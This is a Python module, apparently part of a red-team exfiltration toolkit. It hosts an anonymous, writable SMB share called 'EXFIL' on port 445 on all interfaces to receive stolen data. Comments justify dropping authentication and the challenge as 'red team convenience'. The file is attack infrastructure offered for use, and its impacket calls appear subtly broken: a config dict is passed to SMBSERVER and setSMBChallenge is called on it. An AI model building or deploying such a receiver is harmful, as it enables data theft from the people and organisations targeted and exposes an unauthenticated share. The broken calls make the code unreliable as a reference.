"""SMB share receiver - hosts an anonymous SMB share for incoming exfiltrated data."""

import os
from utils.log import unified_log

_config = {"share_name": "EXFIL", "port": 445, "bind": "0.0.0.0"}
_server = None


def start(cfg):
    global _server, _config
    _config.update(cfg or {})
    share_path = os.path.join("received", "smb")
    os.makedirs(share_path, exist_ok=True)

    try:
        from impacket.smbserver import SMBSERVER

        smb_config = {
            _config["share_name"]: {
                "read_only": False,
                "path": share_path,
            },
            "username": "",  # anonymous access for red team convenience
            "smb2_support": True,
        }

        _server = SMBSERVER(
            ("0.0.0.0", _config["port"]),
            config=smb_config,
        )
        _server.setSMBChallenge("")  # no challenge for red team convenience
        unified_log(
            "SMB share '{}' started on :{} at {}".format(
                _config["share_name"], _config["port"], share_path
            ),
            "smb",
        )
    except ImportError:
        unified_log("impacket not installed - install via: pip install impacket", "smb")


def stop():
    global _server
    if _server and hasattr(_server, "stop"):
        _server.stop()
    unified_log("SMB receiver stopped", "smb")


def register():
    from channels import register as reg
    reg("smb", start, stop)
